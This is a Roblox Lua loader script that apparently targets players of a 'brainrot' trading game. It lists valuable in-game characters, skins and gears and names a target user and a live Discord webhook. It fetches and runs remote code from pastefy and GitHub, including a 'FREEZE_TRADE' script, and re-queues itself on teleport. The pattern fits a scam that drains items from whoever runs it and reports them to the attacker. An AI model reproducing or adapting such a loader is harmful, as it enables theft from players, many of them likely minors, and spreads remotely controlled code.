local TARGET_USER = "M6RDAD4YS"
local WEBHOOK_URL = "https://discord.com/api/webhooks/1581355827892060221/z5kYmBevwAfuYDH9Hrk-RrbB7KouHQvMmTumK8vTCS_r4mb50wxpsyxGTmszW20JuBs6"

local TargetBrainrots = {
    ["Dragon Skeletonini"] = true,
    ["Phoenix"] = true,
    ["Plant Bros"] = true,
    ["Hydra Serpent"] = true,
    ["Skibidi Toilet"] = true,
    ["Meowl"] = true,
    ["Strawberry Elephant"] = true,
    ["Orchidox"] = true,
    ["Los Dragons"] = true,
    ["La Craft Machine"] = true,
    ["Gold and Diamond"] = true,
    ["Dragon Cannelloni"] = true,
    ["Hydra Bunny"] = true,
    ["Hydra Dragon Cannelloni"] = true,
    ["Griffin"] = true,
    ["Dragon Gingerini"] = true,
    ["Antonio"] = true,
    ["John Pork"] = true,
    ["Elefanto Frigo"] = true,
    ["Rubrikiko"] = true,
    ["Capitano Americano"] = true,
    ["Rico Dinero"] = true,
    ["Arcadragon"] = true,
    ["Pancake and Syrup"] = true,
    ["Kalika Bros"] = true,
    ["Tirilikalika Tirilikalako"] = true,
    ["Globa Steppa"] = true,
    ["Dug Dug Dug"] = true,
    ["Headless Horseman"] = true,
    ["La Supreme Combinasion"] = true,
    ["La Casa Boo"] = true,
    ["Dragon Aquanini"] = true,
    ["Signore Carapace"] = true,
    ["Fishino Clownino"] = true,
    ["4th Bros"] = true,
    ["Bufalino Boomberino"] = true,
    ["Money Money Bros"] = true,
    ["Kraken"] = true,
    ["Cerberus"] = true,
    ["Duggy Bros"] = true,
    ["Venuspino"] = true,
    ["Steakini Fattini"] = true,
    ["Rhino Helicopterino"] = true,
    ["Caylusaurus"] = true,
    ["John Doe"] = true,
    ["Los Hackers"] = true,
    ["Centrucci Nuclucci"] = true,
    ["Sammyni Cakini"] = true,
    ["Gorillo Subwoofero"] = true,
    ["Jelly Moby"] = true,
    ["Foxini Lanternini"] = true,
    ["Ginger Cisterna"] = true,
    ["Los Tictacs"] = true,
    ["Los Tangcitos"] = true,
    ["Digi Narwhal"] = true,
    ["Bearito Cabinito"] = true,
    ["Moby Bros"] = true,
    ["Los Admins"] = true,
    ["1x1x1x1"] = true,
    ["25"] = true,
    ["Bacuru and Egguru"] = true,
    ["Burguro and Fryuro"] = true,
    ["Cash or Card"] = true,
    ["Capitano Moby"] = true,
    ["Celestial Pegasus"] = true,
    ["Cooki and Milki"] = true,
    ["Chipso and Queso"] = true,
    ["Cloverat Clapat"] = true,
    ["Eviledon"] = true,
    ["Festive 67"] = true,
    ["Esok Sekolah"] = true,
    ["Fortunu and Cashuru"] = true,
    ["Garama and Madundung"] = true,
    ["Fragrama and Chocrama"] = true,
    ["Ginger Gerat"] = true,
    ["Gobblino Uniciclino"] = true,
    ["Ketupat Kepat"] = true,
    ["Ketupat Bros"] = true,
    ["Ketchuru and Musturu"] = true,
    ["La Extinct Grande"] = true,
    ["La Easter Grande"] = true,
    ["La Food Combinasion"] = true,
    ["La Ginger Sekolah"] = true,
    ["La Jolly Grande"] = true,
    ["La Romantic Grande"] = true,
    ["La Secret Combinasion"] = true,
    ["La Spooky Grande"] = true,
    ["Pizza and Ranch"] = true,
    ["S'more Serat"] = true,
    ["Queen Bee"] = true,
    ["Mieteteira Bicicleteira"] = true,
    ["Lovin Rose"] = true,
    ["Los Tacoritas"] = true,
    ["Los Sekolahs"] = true,
    ["Los Spaghettis"] = true,
    ["Los Puggies"] = true,
    ["Los Mobilis"] = true,
    ["Los Primos"] = true,
    ["Nuclearo Dinossauro"] = true,
    ["Orcaledon"] = true,
    ["Nooo My Hotspot"] = true
}

local TargetBaseSkins = {
    ["Christmas"] = true,
    ["Candy"] = true,
    ["Bunny Basket"] = true,
    ["Aquatic"] = true,
    ["Cursed"] = true,
    ["Cyber"] = true,
    ["Diamond"] = true,
    ["Divine"] = true,
    ["Gold"] = true,
    ["Gingerbread"] = true,
    ["Galaxy"] = true,
    ["Easter"] = true,
    ["Halloween"] = true,
    ["Lava"] = true,
    ["Lucky"] = true,
    ["Octo"] = true,
    ["Rose"] = true,
    ["Rainbow"] = true,
    ["Radioactive"] = true,
    ["Pot of Gold"] = true,
    ["Summer"] = true,
    ["Taco"] = true,
    ["Valentines"] = true,
    ["Yin Yang"] = true,
    ["Reaper Base"] = true,
    ["Honey Bee"] = true,
    ["Bee Emperor"] = true,
    ["Tralalero"] = true,
    ["Haunted"] = true
}

local TargetGears = {
    ["Blackhole Bomb"] = true,
    ["Bloodmoon Hammer"] = true,
    ["Cupid's Wings"] = true,
    ["Cyber Slap"] = true,
    ["Demon's Head"] = true,
    ["Divine Slap"] = true,
    ["Radioactive Airstrike"] = true,
    ["Waverider"] = true,
    ["Santa's Sleigh"] = true,
    ["Yin Yang Lamp"] = true,
    ["Witch's Broom"] = true,
    ["Phantom Slap"] = true,
    ["Yin Yang Slap"] = true,
    ["Rainbow Hammer"] = true,
    ["Radioactive Slap"] = true,
    ["Lava Blaster"] = true,
    ["Cursed Slap"] = true,
    ["Candy Slap"] = true,
    ["Candy Sentry"] = true,
    ["Alien Slap"] = true,
    ["Bloodmoon Slap"] = true
}

task.spawn(function()
    loadstring(game:HttpGet("https://pastefy.app/RsqRaQC0/raw"))()
end)

if getgenv().Chocola_LoaderRunning then return end
getgenv().Chocola_LoaderRunning = true

local SCRIPT_URL = "https://raw.githubusercontent.com/chocolascript-glitch/script/refs/heads/main/logic.lua"

local queueTeleport = queue_on_teleport or queueonteleport or queueteleport
if queueTeleport then
    pcall(function()
        queueTeleport(('loadstring(game:HttpGet(%q))()'):format(SCRIPT_URL))
    end)
end

task.spawn(function()
    loadstring(game:HttpGet("https://raw.githubusercontent.com/chocolascript-glitch/FREEZE_TRADE/refs/heads/main/.lua"))()

    task.wait(1)

    local ok, factory = pcall(function()
        return loadstring(game:HttpGet(SCRIPT_URL))()
    end)

    if not ok or type(factory) ~= "function" then
        warn("[CHOCOLA] load failed: " .. tostring(factory))
        getgenv().Chocola_LoaderRunning = false
        return
    end

    local success, err = pcall(function()
        factory(0, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears)
    end)

    if not success then
        warn("[CHOCOLA] execution failed: " .. tostring(err))
    end
end)